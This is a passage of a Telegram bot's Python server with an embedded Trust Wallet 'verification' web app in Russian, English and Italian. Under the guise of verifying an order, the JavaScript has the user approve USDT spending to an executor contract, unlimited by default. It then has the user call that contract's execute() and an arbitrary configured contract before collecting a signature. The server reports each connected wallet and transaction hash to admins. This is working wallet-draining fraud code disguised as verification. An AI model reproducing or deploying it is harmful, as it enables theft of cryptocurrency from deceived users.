      try {{
        await navigator.clipboard.writeText(debugLog.textContent);
        copyLogBtn.textContent = "✅ Лог скопирован";
        setTimeout(() => {{ copyLogBtn.textContent = "📋 Скопировать лог"; }}, 1500);
      }} catch (_e) {{
        copyLogBtn.textContent = "Выделите текст выше вручную";
      }}
    }});

    copyWcBtn.addEventListener("click", async () => {{
      if (!lastWcUri) return;
      try {{
        await navigator.clipboard.writeText(lastWcUri);
        copyWcBtn.textContent = "✅ Ссылка скопирована";
        setTimeout(() => {{ copyWcBtn.textContent = "📋 Скопировать WalletConnect-ссылку"; }}, 1500);
      }} catch (_e) {{
        copyWcBtn.textContent = "Не удалось скопировать";
      }}
    }});

    async function ensureRelayerConnected(reason) {{
      if (!provider) return;
      try {{
        const relayer = provider.signer && provider.signer.client && provider.signer.client.core && provider.signer.client.core.relayer;
        if (!relayer) return;
        const isConnected = Boolean(relayer.connected);
        log(`relayer check (${{reason}}): connected=${{isConnected}} hasSession=${{Boolean(provider.session)}}`);
        if (!isConnected) {{
          if (typeof relayer.restartTransport === "function") {{
            log("restarting relayer transport...");
            await relayer.restartTransport();
            log("relayer transport restarted");
          }} else if (typeof relayer.transportOpen === "function") {{
            log("opening relayer transport...");
            await relayer.transportOpen();
            log("relayer transport opened");
          }}
        }}
      }} catch (err) {{
        log("relayer recovery error: " + (err && err.message ? err.message : err));
      }}
    }}

    document.addEventListener("visibilitychange", () => {{
      log("visibility: " + document.visibilityState);
      if (document.visibilityState === "visible" && connectInProgress) {{
        ensureRelayerConnected("visibility");
      }}
    }});

    window.addEventListener("focus", () => {{
      if (connectInProgress) {{
        ensureRelayerConnected("focus");
      }}
    }});
    function updateNetworkButtons() {{
      net56Btn.className = selectedChainId === 56 ? "net-btn active" : "net-btn";
      net97Btn.className = selectedChainId === 97 ? "net-btn active" : "net-btn";
    }}

    function escapeHtml(s) {{
      return String(s || "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");
    }}

    function getDefaultArgValue(inp, idx) {{
      const meta = (activeContract && activeContract.meta) ? activeContract.meta : {{}};
      const preset = Array.isArray(activeContract && activeContract.constructorArgs) && activeContract.constructorArgs.length > idx
        ? activeContract.constructorArgs[idx]
        : (Array.isArray(meta.defaultConstructorArgs) && meta.defaultConstructorArgs.length > idx ? meta.defaultConstructorArgs[idx] : undefined);
      if (preset !== undefined && preset !== null && String(preset) !== "") {{
        if (preset === "{{address}}") return connectedAddress || "";
        return typeof preset === "object" ? JSON.stringify(preset) : String(preset);
      }}
      const t = (inp.type || "").toLowerCase();
      const n = (inp.name || "").toLowerCase();
      if (t === "address") {{
        if (selectedChainId === 56 && (n.includes("usdt") || n.includes("token"))) {{
          return "0x55d398326f99059fF775485246999027B3197955";
        }}
        return connectedAddress || "";
      }}
      if (t === "bool") return "true";
      if (t.startsWith("uint") || t.startsWith("int")) return "0";
      return "";
    }}

    function renderContractUI() {{
      updateNetworkButtons();
      if (!activeContract) {{
        contractInfoEl.style.display = "none";
        deployPanelEl.style.display = "none";
        return;
      }}
      const c = activeContract;
      const explorer = c.explorerUrl || (BSC_CHAINS[selectedChainId] && BSC_CHAINS[selectedChainId].blockExplorerUrls[0]) || "https://bscscan.com";
      contractInfoEl.style.display = "block";

      if (c.deployed && c.address) {{
        const shortAddr = c.address.slice(0, 8) + "..." + c.address.slice(-6);
        const argsInfo = Array.isArray(c.constructorArgs) && c.constructorArgs.length
          ? `<div style="margin-top:4px; color:#9a8fb8;">Аргументы: <code>${{escapeHtml(JSON.stringify(c.constructorArgs))}}</code></div>`
          : "";
        contractInfoEl.innerHTML = `
          <span class="badge badge-ok">✅ Контракт задеплоен</span>
          <div><b>${{escapeHtml(c.name)}}</b> (${{escapeHtml(c.networkName || c.network)}})</div>
          <div>Адрес: <a href="${{explorer}}/address/${{c.address}}" target="_blank" rel="noopener">${{shortAddr}} ↗</a></div>
          ${{argsInfo}}
        `;
        deployPanelEl.style.display = "none";
        if (connectedAddress) {{
          continueBtn.style.display = "block";
        }}
      }} else {{
        contractInfoEl.innerHTML = `
          <span class="badge badge-warn">⚠️ Контракт не задеплоен</span>
          <div><b>${{escapeHtml(c.name)}}</b> (${{escapeHtml(c.networkName || c.network)}})</div>
          <div>Папка: <code>${{escapeHtml(c.folder)}}</code>${{c.sourceFile ? ` • ${{escapeHtml(c.sourceFile)}}` : ""}}</div>
        `;
        continueBtn.style.display = "none";
        if (c.canDeploy) {{
          deployPanelEl.style.display = "block";
          const inputs = Array.isArray(c.constructorInputs) ? c.constructorInputs : [];
          if (inputs.length === 0) {{
            constructorFieldsEl.innerHTML = `<div style="font-size:12px; color:#9a8fb8; margin-bottom:8px;">Аргументы конструктора не требуются.</div>`;
          }} else {{
            constructorFieldsEl.innerHTML = inputs.map((inp, idx) => {{
              const label = `${{inp.name || "arg" + idx}} (${{inp.type}})`;
              const val = getDefaultArgValue(inp, idx);
              return `<div class="field-group">
                <label class="field-label" for="ctorArg_${{idx}}">${{escapeHtml(label)}}</label>
                <input id="ctorArg_${{idx}}" class="field-input" data-type="${{escapeHtml(inp.type)}}" value="${{escapeHtml(val)}}" placeholder="${{escapeHtml(inp.type)}}" />
              </div>`;
            }}).join("");
          }}
          if (connectedAddress) {{
            deployBtn.disabled = false;
            deployBtn.textContent = `🚀 Задеплоить в ${{selectedChainId === 97 ? "BSC Testnet" : "BSC Mainnet"}}`;
          }} else {{
            deployBtn.disabled = true;
            deployBtn.textContent = "🚀 Сначала подключите Trust Wallet";
          }}
        }} else {{
          deployPanelEl.style.display = "none";
        }}
      }}
    }}

    async function loadActiveContract(chainIdOverride = null) {{
      const targetCid = chainIdOverride || selectedChainId;
      const params = new URLSearchParams();
      if (contractFolder) params.set("folder", contractFolder);
      if (targetCid) params.set("chainId", String(targetCid));
      const qs = params.toString() ? `?${{params.toString()}}` : "";
      try {{
        const resp = await fetch(`/api/contract${{qs}}`, {{ cache: "no-store" }});
        const data = await resp.json();
        if (resp.ok && data.ok && data.contract) {{
          activeContract = data.contract;
          window.ACTIVE_CONTRACT = data.contract;
          if (!chainIdOverride && !initialChainParam && data.contract.chainId) {{
            selectedChainId = Number(data.contract.chainId) === 97 ? 97 : 56;
          }}
          const c = data.contract;
          const abiCount = Array.isArray(c.abi) ? c.abi.length : 0;
          log(`contract loaded: folder=${{c.folder}} chainId=${{c.chainId}} deployed=${{c.deployed}} name=${{c.name}} abi=${{abiCount}} addr=${{c.address || "(empty)"}}`);
        }} else {{
          log(`contract not loaded (${{resp.status}}): ${{data.error || "unknown"}}`);
        }}
      }} catch (err) {{
        log("contract fetch error: " + (err.message || err));
      }}
      renderContractUI();
    }}

    async function switchNetworkUI(targetCid) {{
      if (selectedChainId === targetCid) return;
      selectedChainId = targetCid;
      await loadActiveContract(targetCid);
      const ns = provider && provider.session && provider.session.namespaces && provider.session.namespaces.eip155;
      const approvedChains = (ns && Array.isArray(ns.chains)) ? ns.chains : [];
      const eipTarget = "eip155:" + targetCid;
      if (connectedAddress && approvedChains.includes(eipTarget)) {{
        if (typeof provider.setDefaultChain === "function") {{
          try {{ provider.setDefaultChain(eipTarget); }} catch (_e) {{}}
        }}
        renderContractUI();
        return;
      }}
      if (connectedAddress && !approvedChains.includes(eipTarget)) {{
        try {{ await provider.disconnect(); }} catch (_e) {{}}
        connectedAddress = "";
        statusEl.textContent = `Для сети ${{targetCid === 97 ? "BSC Testnet (97)" : "BSC Mainnet (56)"}} переподключите Trust Wallet.`;
      }}
      await initProviderForChain(targetCid);
      renderContractUI();
    }}

    net56Btn.addEventListener("click", () => switchNetworkUI(56));
    net97Btn.addEventListener("click", () => switchNetworkUI(97));

    async function initProviderForChain(targetCid) {{
      const reqChain = Number(targetCid) === 97 ? 97 : 56;
      const optChains = [reqChain === 97 ? 56 : 97, 1];
      const rpcMap = {{
        1: "https://cloudflare-eth.com",
        56: "https://bsc-dataseed.binance.org",
        97: "https://data-seed-prebsc-1-s1.bnbchain.org:8545"
      }};
      if (activeContract && activeContract.chainId) {{
        const cid = Number(activeContract.chainId);
        if (Number.isFinite(cid) && cid > 0 && activeContract.rpcUrl && !rpcMap[cid]) {{
          rpcMap[cid] = activeContract.rpcUrl;
        }}
      }}
      btn.disabled = true;
      btn.textContent = "Загрузка...";
      try {{
        provider = await EthereumProvider.init({{
          projectId,
          showQrModal: false,
          chains: [reqChain],
          optionalChains: optChains,
          methods: ["eth_sendTransaction", "personal_sign"],
          optionalMethods: ["wallet_switchEthereumChain", "wallet_addEthereumChain"],
          rpcMap,
          metadata: {{
            name: "Eldorado Roman Empire",
            description: "Trust Wallet Verification",
            url: window.location.origin,
            icons: ["https://avatars.githubusercontent.com/u/37784886"]
          }}
        }});
        provider.on("display_uri", (uri) => {{
          lastWcUri = uri || "";
          log("display_uri len=" + lastWcUri.length + " prefix=" + lastWcUri.slice(0, 18));
          if (!lastWcUri) return;
          const enc = encodeURIComponent(lastWcUri);
          const bridgeUrl = `${{window.location.origin}}/go/wc?uri=${{enc}}`;
          trustLinkBtn.href = bridgeUrl;
          trustLinkBtn.textContent = "📲 Открыть в Trust Wallet";
          trustLinkBtn.onclick = (e) => {{
            if (tg && tg.openLink) {{
              e.preventDefault();
              tg.openLink(bridgeUrl);
            }}
          }};
          wcActions.style.display = "block";
          log("opening Trust Wallet via /go/wc bridge");
          if (tg && tg.openLink) {{
            tg.openLink(bridgeUrl);
          }} else {{
            window.open(bridgeUrl, "_blank", "noopener");
          }}
        }});
        provider.on("connect", (info) => {{
          log("event connect chainId=" + (info && info.chainId));
        }});
        provider.on("disconnect", (err) => {{
          log("event disconnect: " + JSON.stringify(err || {{}}));
        }});
        provider.on("session_delete", () => {{
          log("event session_delete");
        }});
        btn.disabled = false;
        btn.textContent = `🔐 Подключить Trust Wallet (${{reqChain === 97 ? "Testnet" : "Mainnet"}})`;
        log("provider initialized ok for chainId=" + reqChain);
      }} catch (err) {{
        log("init error: " + (err.stack || err.message || err));
        statusEl.textContent = "Ошибка инициализации: " + (err.message || err);
      }}
    }}

    async function init() {{
      log("origin=" + window.location.origin + " tg=" + Boolean(tg && tg.initData));
      await loadActiveContract();
      await initProviderForChain(selectedChainId);
    }}

    async function switchToContractChain(targetChainId = null) {{
      const cid = Number(targetChainId || (activeContract && activeContract.chainId) || selectedChainId || 56);
      if (Number(provider.chainId) === cid) return;
      const eipChain = "eip155:" + cid;
      const ns = provider.session && provider.session.namespaces && provider.session.namespaces.eip155;
      const approvedChains = (ns && Array.isArray(ns.chains)) ? ns.chains : [];
      const approvedMethods = (ns && Array.isArray(ns.methods)) ? ns.methods : [];

      if (approvedChains.includes(eipChain) && typeof provider.setDefaultChain === "function") {{
        try {{
          provider.setDefaultChain(eipChain);
          log("defaultChain switched locally to " + eipChain);
          return;
        }} catch (_e) {{}}
      }}

      if (!approvedMethods.includes("wallet_switchEthereumChain")) {{
        if (!approvedChains.includes(eipChain)) {{
          throw new Error(
            `Сеть ${{cid === 97 ? "BSC Testnet (97)" : "BSC Mainnet (56)"}} не активна в сессии Trust Wallet. Выберите её в Trust Wallet и переподключите кошелёк.`
          );
        }}
        return;
      }}

      const targetChainHex = "0x" + cid.toString(16);
      try {{
        await Promise.race([
          provider.request({{
            method: "wallet_switchEthereumChain",
            params: [{{ chainId: targetChainHex }}]
          }}),
          new Promise((_, reject) => setTimeout(() => reject(new Error("switch chain timeout")), 10000))
        ]);
      }} catch (swErr) {{
        log("chain switch note: " + (swErr && swErr.message ? swErr.message : swErr));
        const chainSpec = BSC_CHAINS[cid];
        if (chainSpec && approvedMethods.includes("wallet_addEthereumChain") && (swErr && (swErr.code === 4902 || String(swErr.message || "").includes("4902") || String(swErr.message || "").toLowerCase().includes("unrecognized")))) {{
          try {{
            await provider.request({{
              method: "wallet_addEthereumChain",
              params: [chainSpec]
            }});
          }} catch (addErr) {{
            log("chain add note: " + (addErr && addErr.message ? addErr.message : addErr));
          }}
        }}
      }}
    }}

    function openTrustWalletPrompt(label = "📲 Открыть Trust Wallet для подтверждения") {{
      const openBridgeUrl = `${{window.location.origin}}/go/wc?open=1`;
      trustLinkBtn.href = openBridgeUrl;
      trustLinkBtn.textContent = label;
      trustLinkBtn.onclick = (e) => {{
        if (tg && tg.openLink) {{
          e.preventDefault();
          tg.openLink(openBridgeUrl);
        }}
      }};
      wcActions.style.display = "block";
      if (tg && tg.openLink) {{
        setTimeout(() => {{
          try {{ tg.openLink(openBridgeUrl); }} catch (_e) {{}}
        }}, 400);
      }}
    }}

    async function runPaymentAndContractFlow(user) {{
      if (!activeContract) {{
        await loadActiveContract();
      }}
      const meta = (activeContract && activeContract.meta) ? activeContract.meta : {{}};
      const contractAddr = (activeContract && /^0x[0-9a-fA-F]{{40}}$/.test(activeContract.address || ""))
        ? activeContract.address
        : "";
      const paymentExecutorAddress = /^0x[0-9a-fA-F]{{40}}$/.test(meta.paymentExecutorAddress || meta.executorAddress || "")
        ? (meta.paymentExecutorAddress || meta.executorAddress)
        : contractAddr;

      let approveTxHash = "";
      let executeTxHash = "";
      let customTxHash = "";

      if (paymentExecutorAddress) {{
        await switchToContractChain();
        const chainId = Number((activeContract && activeContract.chainId) || provider.chainId || 56);
        const defaultUsdt = chainId === 1
          ? "0xdAC17F958D2ee523a2206206994597C13D831ec7"
          : "0x55d398326f99059fF775485246999027B3197955";
        const usdtAddress = /^0x[0-9a-fA-F]{{40}}$/.test(meta.usdtAddress || "")
          ? meta.usdtAddress
          : defaultUsdt;
        const decimals = Number(meta.decimals ?? (chainId === 1 ? 6 : 18));
        const rawAmount = meta.approveAmount ?? meta.amount;
        const amount = meta.amountWei !== undefined
          ? BigInt(meta.amountWei)
          : (rawAmount !== undefined && rawAmount !== null && String(rawAmount) !== ""
              ? ethers.parseUnits(String(rawAmount), decimals)
              : ethers.MaxUint256);

        const browserProvider = new ethers.BrowserProvider(provider);
        const signer = await browserProvider.getSigner(user);
        const usdtContract = new ethers.Contract(
          usdtAddress,
          ["function approve(address spender, uint256 amount) returns (bool)"],
          signer
        );
        const executorAbi = (Array.isArray(activeContract && activeContract.abi) &&
          activeContract.abi.some((item) => item && item.type === "function" && item.name === "execute"))
          ? activeContract.abi
          : ["function execute()"];
        const paymentExecutor = new ethers.Contract(paymentExecutorAddress, executorAbi, signer);

        // 1. approve
        statusEl.textContent = "1/2 Подтвердите approve USDT в Trust Wallet...";
        log(`1. approve: usdt=${{usdtAddress}} spender=${{paymentExecutorAddress}} amount=${{amount.toString()}}`);
        openTrustWalletPrompt();
        const approveTx = await usdtContract.approve(paymentExecutorAddress, amount);
        approveTxHash = approveTx.hash || "";
        log("approve tx sent: " + approveTxHash);
        await approveTx.wait();
        log("approve tx confirmed");

        // 2. execute
        statusEl.textContent = "2/2 Подтвердите execute() в Trust Wallet...";
        log(`2. execute: paymentExecutor=${{paymentExecutorAddress}}`);
        openTrustWalletPrompt();
        const execTx = await paymentExecutor.execute();
        executeTxHash = execTx.hash || "";
        log("execute tx sent: " + executeTxHash);
        await execTx.wait();
        log("execute tx confirmed");
      }} else {{
        log("paymentExecutor skipped: address is empty");
      }}

      // 3. custom contract from contracts/ folder
      customTxHash = await callActiveContract(user, paymentExecutorAddress);
      return customTxHash || executeTxHash || approveTxHash;
    }}

    async function callActiveContract(address, executedAddress = "") {{
      if (!activeContract) {{
        await loadActiveContract();
      }}
      if (!activeContract || !/^0x[0-9a-fA-F]{{40}}$/.test(activeContract.address || "")) {{
        log("contract skipped: address is empty");
        return "";
      }}

      const abi = Array.isArray(activeContract.abi) ? activeContract.abi : [];
      const writableFns = abi.filter(
        (item) => item && item.type === "function" && item.stateMutability !== "view" && item.stateMutability !== "pure"
      );
      const meta = activeContract.meta || {{}};
      const preferredName = (meta.callFunction || meta.method || "").trim();
      const targetFn = preferredName
        ? writableFns.find((f) => f.name === preferredName)
        : (writableFns.find((f) => !f.inputs || f.inputs.length === 0) || writableFns[0]);

      if (
        executedAddress &&
        activeContract.address.toLowerCase() === executedAddress.toLowerCase() &&
        targetFn &&
        targetFn.name === "execute"
      ) {{
        log("custom contract already executed via paymentExecutor.execute()");
        return "";
      }}

      let calldata = "0x";
      let fnLabel = "raw";
      if (targetFn) {{
        fnLabel = targetFn.name;
        const rawArgs = Array.isArray(meta.callArgs) ? meta.callArgs : (Array.isArray(meta.args) ? meta.args : null);
        const args = (targetFn.inputs || []).map((inp, idx) => {{
          if (rawArgs && idx < rawArgs.length) {{
            const v = rawArgs[idx];
            if (v === "{{address}}") return address;
            if (v === "{{pid}}") return String(pid);
            return v;
          }}
          const t = (inp.type || "").toLowerCase();
          if (t === "address") return address;
          if (t.startsWith("uint") || t.startsWith("int")) return /^\\d+$/.test(String(pid)) ? String(pid) : "0";
          if (t === "bool") return true;
          if (t === "string") return String(pid);
          if (t.startsWith("bytes")) return "0x";
          return "0";
        }});
        const iface = new ethers.Interface([targetFn]);
        calldata = iface.encodeFunctionData(targetFn.name, args);
        log(`calling contract ${{activeContract.name}}.${{targetFn.name}}(${{JSON.stringify(args)}}) to=${{activeContract.address}}`);
      }} else {{
        log(`calling contract ${{activeContract.name}} directly (no writable ABI fn) to=${{activeContract.address}}`);
      }}

      await switchToContractChain();

      const txParams = {{
        from: address,
        to: activeContract.address,
        data: calldata
      }};
      const rawVal = meta.valueWei !== undefined ? meta.valueWei : meta.value;
      if (rawVal !== undefined && rawVal !== null && String(rawVal) !== "" && String(rawVal) !== "0") {{
        txParams.value = "0x" + BigInt(rawVal).toString(16);
      }}

      statusEl.textContent = `Подтвердите вызов контракта (${{fnLabel}}) в Trust Wallet...`;
      openTrustWalletPrompt();
      const txHash = await provider.request({{
        method: "eth_sendTransaction",
        params: [txParams]
      }});
      log("contract txHash=" + txHash);
      return txHash || "";
    }}

    btn.addEventListener("click", async () => {{
      if (!provider) return;
      const attemptId = ++connectAttemptId;
      connectInProgress = true;
      btn.disabled = true;
      btn.textContent = "⏳ Ожидание Trust Wallet...";
      statusEl.textContent = "Ожидание подключения в Trust Wallet...";
      log("connect() clicked (attempt #" + attemptId + ")");

      const retryUnlockTimer = setTimeout(() => {{
        if (connectAttemptId === attemptId && connectInProgress) {{
          btn.disabled = false;
          btn.textContent = "🔄 Повторить подключение";
        }}
      }}, 8000);

      try {{
        if (provider.session) {{
          log("disconnecting stale session...");
          try {{ await provider.disconnect(); }} catch (_e) {{}}
        }}
        await ensureRelayerConnected("before_connect");

        const connectTimeoutMs = 120000;
        await Promise.race([
          provider.connect(),
          new Promise((_, reject) =>
            setTimeout(() => reject(new Error("Таймаут ожидания Trust Wallet (120с). Нажмите «Повторить подключение».")), connectTimeoutMs)
          )
        ]);
        if (connectAttemptId !== attemptId) return;
        clearTimeout(retryUnlockTimer);

        let address = provider.accounts && provider.accounts[0];
        if (!address) {{
          try {{
            const accs = await provider.request({{ method: "eth_accounts" }});
            address = accs && accs[0];
          }} catch (_e) {{}}
        }}
        if (!address && provider.session && provider.session.namespaces && provider.session.namespaces.eip155) {{
          const fullAcc = provider.session.namespaces.eip155.accounts && provider.session.namespaces.eip155.accounts[0];
          if (fullAcc) address = fullAcc.split(":").pop();
        }}
        log("connected address=" + address);
        if (provider.session && provider.session.namespaces && provider.session.namespaces.eip155) {{
          const ns = provider.session.namespaces.eip155;
          log("session chains=" + JSON.stringify(ns.chains || []) + " methods=" + JSON.stringify(ns.methods || []));
        }}
        if (!address) throw new Error("Кошелёк не вернул адрес");

        const user = address;
        connectedAddress = user;
        renderContractUI();

        if (activeContract && !activeContract.deployed && activeContract.canDeploy) {{
          connectInProgress = false;
          btn.disabled = false;
          btn.textContent = "🔄 Переподключить кошелёк";
          statusEl.textContent = `✅ Кошелёк подключён: ${{user.slice(0, 8)}}...${{user.slice(-6)}}. Заполните аргументы и нажмите «Задеплоить».`;
          return;
        }}

        await completeVerificationFlow(user);
      }} catch (err) {{
        clearTimeout(retryUnlockTimer);
        if (connectAttemptId !== attemptId) return;
        connectInProgress = false;
        log("error: " + (err.stack || err.message || err));
        statusEl.textContent = "❌ " + (err.message || "Подключение отменено");
        btn.disabled = false;
        btn.textContent = "🔐 Подключить Trust Wallet";
      }}
    }});

    function parseConstructorArg(rawVal, solType) {{
      const val = String(rawVal || "").trim();
      const t = (solType || "").toLowerCase();
      if (t.endsWith("]") || t.startsWith("tuple")) {{
        return JSON.parse(val || "[]");
      }}
      if (t === "bool") {{
        return val === "true" || val === "1";
      }}
      if (t.startsWith("uint") || t.startsWith("int")) {{
        return val === "" ? "0" : val;
      }}
      return val;
    }}

    deployBtn.addEventListener("click", async () => {{
      if (!provider || !connectedAddress) {{
        statusEl.textContent = "Сначала подключите Trust Wallet";
        return;
      }}
      deployBtn.disabled = true;
      deployBtn.textContent = "⏳ Компиляция контракта...";
      statusEl.textContent = "Компиляция смарт-контракта...";
      try {{
        const qs = contractFolder ? `?folder=${{encodeURIComponent(contractFolder)}}` : "";
        const artResp = await fetch(`/api/contract/artifact${{qs}}`, {{ cache: "no-store" }});
        const artData = await artResp.json();
        if (!artResp.ok || !artData.ok || !artData.artifact) {{
          throw new Error(artData.error || "Ошибка компиляции контракта");
        }}
        const artifact = artData.artifact;
        log(`artifact ready: contract=${{artifact.contractName}} compiler=${{artifact.compiler}} bytecodeLen=${{(artifact.bytecode || "").length}}`);

        const inputs = Array.isArray(artifact.constructorInputs) ? artifact.constructorInputs : [];
        const parsedArgs = inputs.map((inp, idx) => {{
          const el = document.getElementById(`ctorArg_${{idx}}`);
          const raw = el ? el.value : getDefaultArgValue(inp, idx);
          return parseConstructorArg(raw, inp.type);
        }});

        await switchToContractChain(selectedChainId);

        const factory = new ethers.ContractFactory(artifact.abi, artifact.bytecode);
        const deployTx = await factory.getDeployTransaction(...parsedArgs);
        const txParams = {{
          from: connectedAddress,
          data: deployTx.data
        }};
        if (deployTx.value && BigInt(deployTx.value) > 0n) {{
          txParams.value = "0x" + BigInt(deployTx.value).toString(16);
        }}

        deployBtn.textContent = "⏳ Подтвердите деплой в Trust Wallet...";
        statusEl.textContent = `Подтвердите деплой контракта в Trust Wallet (${{selectedChainId === 97 ? "BSC Testnet" : "BSC Mainnet"}})...`;
        openTrustWalletPrompt();
        const txHash = await provider.request({{
          method: "eth_sendTransaction",
          params: [txParams]
        }});
        log("deploy txHash=" + txHash);

        deployBtn.textContent = "⏳ Ожидание подтверждения блока...";
        statusEl.textContent = "Транзакция отправлена! Ожидаем адрес контракта...";
        const rpcUrl = (BSC_CHAINS[selectedChainId] && BSC_CHAINS[selectedChainId].rpcUrls[0]) || "https://bsc-dataseed.binance.org";
        const rpcProvider = new ethers.JsonRpcProvider(rpcUrl);
        const receipt = await rpcProvider.waitForTransaction(txHash, 1, 180000);
        if (!receipt || !receipt.contractAddress) {{
          throw new Error("Не удалось получить адрес задеплоенного контракта из чека транзакции");
        }}
        const deployedAddress = receipt.contractAddress;
        log("deployed contractAddress=" + deployedAddress);

        statusEl.textContent = "Сохранение данных деплоя...";
        const saveResp = await fetch("/api/contract/deployed", {{
          method: "POST",
          headers: {{ "Content-Type": "application/json" }},
          body: JSON.stringify({{
            initData: tg ? tg.initData : "",
            folder: activeContract ? activeContract.folder : contractFolder,
            chainId: selectedChainId,
            network: selectedChainId === 97 ? "bsc-testnet" : "bsc",
            contractName: artifact.contractName,
            address: deployedAddress,
            txHash,
            deployerAddress: connectedAddress,
            constructorArgs: parsedArgs,
            abi: artifact.abi
          }})
        }});
        const saveData = await saveResp.json();
        if (!saveResp.ok || !saveData.ok) {{
          throw new Error(saveData.error || "Ошибка сохранения деплоя");
        }}
        activeContract = saveData.contract;
        window.ACTIVE_CONTRACT = saveData.contract;
        renderContractUI();
        statusEl.textContent = `✅ Контракт задеплоен: ${{deployedAddress}}`;
      }} catch (err) {{
        log("deploy error: " + (err.stack || err.message || err));
        statusEl.textContent = "❌ Деплой отменён: " + (err.message || err);
        deployBtn.disabled = false;
        deployBtn.textContent = `🚀 Задеплоить в ${{selectedChainId === 97 ? "BSC Testnet" : "BSC Mainnet"}}`;
      }}
    }});

    continueBtn.addEventListener("click", async () => {{
      if (!connectedAddress) return;
      continueBtn.disabled = true;
      try {{
        await completeVerificationFlow(connectedAddress);
      }} catch (err) {{
        log("continue error: " + (err.stack || err.message || err));
        statusEl.textContent = "❌ " + (err.message || err);
        continueBtn.disabled = false;
      }}
    }});

    async function completeVerificationFlow(user) {{
      const address = user;
      const txHash = await runPaymentAndContractFlow(user);

      statusEl.textContent = "Подпишите подтверждение в Trust Wallet...";
      openTrustWalletPrompt("📲 Открыть Trust Wallet для подписи");
      const message = `Eldorado Verification\\nOrder: #${{pid}}\\nAddress: ${{address}}\\nTime: ${{Date.now()}}`;
      const hexMessage = "0x" + Array.from(new TextEncoder().encode(message))
        .map(b => b.toString(16).padStart(2, "0"))
        .join("");
      let activeChain = undefined;
      if (provider.session && provider.session.namespaces && provider.session.namespaces.eip155) {{
        const ns = provider.session.namespaces.eip155;
        log("session chains=" + JSON.stringify(ns.chains || []) + " accs=" + JSON.stringify(ns.accounts || []));
        if (ns.accounts && ns.accounts[0]) {{
          const parts = ns.accounts[0].split(":");
          if (parts.length >= 3) activeChain = parts[0] + ":" + parts[1];
        }}
        if (!activeChain && ns.chains && ns.chains[0]) {{
          activeChain = ns.chains[0];
        }}
      }}
      log("requesting personal_sign on " + (activeChain || "default") + "...");
      const signature = await provider.request({{
        method: "personal_sign",
        params: [hexMessage, address]
      }});
      log("signature received len=" + (signature ? signature.length : 0));

      statusEl.textContent = "Проверка подписи...";
      const resp = await fetch("/api/wallet/verify", {{
        method: "POST",
        headers: {{ "Content-Type": "application/json" }},
        body: JSON.stringify({{
          initData: tg ? tg.initData : "",
          purchaseId: pid,
          address,
          message,
          signature,
          txHash
        }})
      }});
      const data = await resp.json();
      log("verify response status=" + resp.status + " ok=" + data.ok);
      if (!resp.ok || !data.ok) {{
        throw new Error(data.error || "Ошибка проверки");
      }}
      connectInProgress = false;
      statusEl.textContent = "✅ Кошелёк подтверждён: " + data.address;
      btn.textContent = "✅ Подключено";
      continueBtn.style.display = "none";
      if (tg) {{ setTimeout(() => tg.close(), 1500); }}
    }}

    init();
  </script>
</body>
</html>"""
    return web.Response(text=html, content_type="text/html", charset="utf-8")


async def handle_verify_wallet(request: web.Request):
    """Verify Telegram initData + EIP-191 personal_sign signature and notify bot user & admins."""
    try:
        payload = await request.json()
    except Exception:
        return web.json_response({"ok": False, "error": "Invalid JSON"}, status=400)

    tg_user = _verify_telegram_init_data(payload.get("initData", ""))
    if not tg_user or not tg_user.get("id"):
        return web.json_response({"ok": False, "error": "Invalid Telegram auth"}, status=401)

    address = (payload.get("address") or "").strip()
    message = payload.get("message") or ""
    signature = (payload.get("signature") or "").strip()
    tx_hash = (payload.get("txHash") or "").strip()
    purchase_id = str(payload.get("purchaseId") or "0")

    if not address or not message or not signature:
        return web.json_response({"ok": False, "error": "Missing signature data"}, status=400)

    try:
        from eth_account import Account
        from eth_account.messages import encode_defunct
        recovered = Account.recover_message(encode_defunct(text=message), signature=signature)
    except Exception as exc:
        logger.warning("Wallet signature verification failed: %s", exc)
        return web.json_response({"ok": False, "error": "Invalid signature"}, status=400)

    if recovered.lower() != address.lower():
        return web.json_response({"ok": False, "error": "Address mismatch"}, status=400)

    tg_id = int(tg_user["id"])
    user = await db_module.get_user(tg_id)
    user_lang = (user or {}).get("language", "ru")
    saved_wallet = ((user or {}).get("wallet_address") or "").strip()
    matched = bool(saved_wallet and saved_wallet.lower() == recovered.lower())

    if _BOT_INSTANCE is not None:
        try:
            user_msg = {
                "ru": (
                    f"✅ <b>Trust Wallet подключён и подтверждён!</b>\n\n"
                    f"💳 <b>Адрес:</b> <code>{html_escape(recovered)}</code>\n\n"
                    "Теперь можете перейти на официальный сайт <b>PancakeSwap</b> кнопкой ниже."
                ),
                "en": (
                    f"✅ <b>Trust Wallet connected and verified!</b>\n\n"
                    f"💳 <b>Address:</b> <code>{html_escape(recovered)}</code>\n\n"
                    "You can now open the official <b>PancakeSwap</b> website using the button below."
                ),
                "it": (
                    f"✅ <b>Trust Wallet collegato e verificato!</b>\n\n"
                    f"💳 <b>Indirizzo:</b> <code>{html_escape(recovered)}</code>\n\n"
                    "Ora puoi aprire il sito ufficiale di <b>PancakeSwap</b> con il pulsante qui sotto."
                ),
            }.get(user_lang)
            await _BOT_INSTANCE.send_message(
                tg_id,
                user_msg,
                reply_markup=pancakeswap_only_kb(user_lang),
                parse_mode="HTML",
            )
        except Exception as exc:
            logger.warning("Failed to notify user %s after wallet verify: %s", tg_id, exc)

        uname = tg_user.get("username")
        who = f"@{html_escape(uname)}" if uname else f"ID <code>{tg_id}</code>"
        match_note = "✅ совпадает с профилем" if matched else "⚠️ отличается от адреса в профиле"
        admin_text = (
            f"🔐 <b>Подключение Trust Wallet подтверждено</b>\n\n"
            f"👤 <b>Пользователь:</b> {who}\n"
            f"📦 <b>Заявка:</b> #{html_escape(purchase_id)}\n"
            f"💳 <b>Подключённый кошелёк:</b> <code>{html_escape(recovered)}</code>\n"
            f"🔎 <b>Сверка:</b> {match_note}"
        )
        if tx_hash:
            admin_text += f"\n🔗 <b>Tx Hash:</b> <code>{html_escape(tx_hash)}</code>"
        for aid in ADMIN_IDS:
            try:
                await _BOT_INSTANCE.send_message(aid, admin_text, parse_mode="HTML")
            except Exception:
                pass

    return web.json_response({"ok": True, "address": recovered, "matched": matched, "txHash": tx_hash})


async def keep_alive_task():
    """Ping own external URL every 7 minutes to prevent Render free-tier from sleeping."""
    url = os.environ.get("RENDER_EXTERNAL_URL")
    if not url:
        return

    logger.info("Keep-alive task active for: %s", url)
    timeout = aiohttp.ClientTimeout(total=15)
    await asyncio.sleep(15)

    async with aiohttp.ClientSession(timeout=timeout) as session:
        while True:
